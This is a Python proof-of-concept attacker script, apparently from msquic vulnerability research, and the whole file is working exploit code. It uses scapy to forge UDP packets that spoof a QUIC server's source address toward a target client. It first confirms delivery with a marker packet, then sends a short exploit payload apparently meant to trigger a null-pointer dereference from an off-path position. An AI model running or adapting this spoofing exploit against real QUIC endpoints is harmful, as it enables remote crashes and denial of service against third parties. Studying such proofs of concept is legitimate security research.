#!/usr/bin/env python3
import json,pathlib,socket,subprocess,time
from scapy.all import Ether,IP,UDP,Raw,sendp,get_if_hwaddr,getmacbyip
ROOT=pathlib.Path("msquic-punch-results/attacker");ROOT.mkdir(parents=True,exist_ok=True)
COORD="security-research/msquic-v2-retry-null-deref/nettest-coord.py"
def wait(name,path,secs="240"):subprocess.run(["python3",COORD,"wait",name,str(path),secs],check=True)
client=ROOT/"client-ready.json";ready=ROOT/"quic-ready.json"
wait("client-ready.json",client,"900");wait("quic-ready.json",ready,"300")
c=json.loads(client.read_text());q=json.loads(ready.read_text())
if c["server_peer"]!=q["server_peer"]:raise SystemExit(f"FAIL peer tuple disagreement {c['server_peer']} != {q['server_peer']}")
server_ip,server_port=q["server_peer"].rsplit(":",1);target_ip,target_port=q["client_remote"].rsplit(":",1)
attacker_ip=subprocess.check_output(["curl","-4","-fsS","https://api.ipify.org"],text=True,timeout=15).strip()
if attacker_ip in (server_ip,target_ip):raise SystemExit("FAIL: attacker not on independent public endpoint")
route=subprocess.check_output(["route","-n","get","default"],text=True)
iface=next((x.split(":",1)[1].strip() for x in route.splitlines() if x.strip().startswith("interface:")),None)
gw=next((x.split(":",1)[1].strip() for x in route.splitlines() if x.strip().startswith("gateway:")),None)
if not iface or not gw:raise SystemExit("FAIL: no default interface")
dmac=getmacbyip(gw);smac=get_if_hwaddr(iface)
if not dmac:raise SystemExit("FAIL: no gateway MAC")
rows=[]
def send(payload,label):
 p=Ether(src=smac,dst=dmac)/IP(src=server_ip,dst=target_ip,ttl=64,id=0x2680 if label=="marker" else 0x2681)/UDP(sport=int(server_port),dport=int(target_port))/Raw(load=payload)
 parsed=Ether(bytes(p));row={"label":label,"attacker_public_ip":attacker_ip,"spoofed_source":f"{server_ip}:{server_port}","target":f"{target_ip}:{target_port}","payload_hex":payload.hex(),"ipv4_checksum":hex(parsed[IP].chksum),"udp_checksum":hex(parsed[UDP].chksum)}
 print("ATTACK_PACKET="+json.dumps(row,sort_keys=True),flush=True);sendp(p,iface=iface,count=1,verbose=False);rows.append(row)
send(b"OFFPATH-MARKER","marker")
marker=ROOT/"marker-received.json";deadline=time.time()+30
while time.time()<deadline:
 try:wait("marker-received.json",marker,"3");break
 except subprocess.CalledProcessError:time.sleep(1)
if not marker.exists():
 (ROOT/"attacker-result.json").write_text(json.dumps({"marker_received":False,"rows":rows},indent=2)+"\n")
 raise SystemExit("FAIL: target did not receive spoofed peer marker")
send(bytes.fromhex("806b3343cf0000"),"exploit")
(ROOT/"attacker-result.json").write_text(json.dumps({"marker_received":True,"rows":rows},indent=2)+"\n")
print("SPOOF_MARKER_CONFIRMED_EXPLOIT_SENT=1",flush=True)
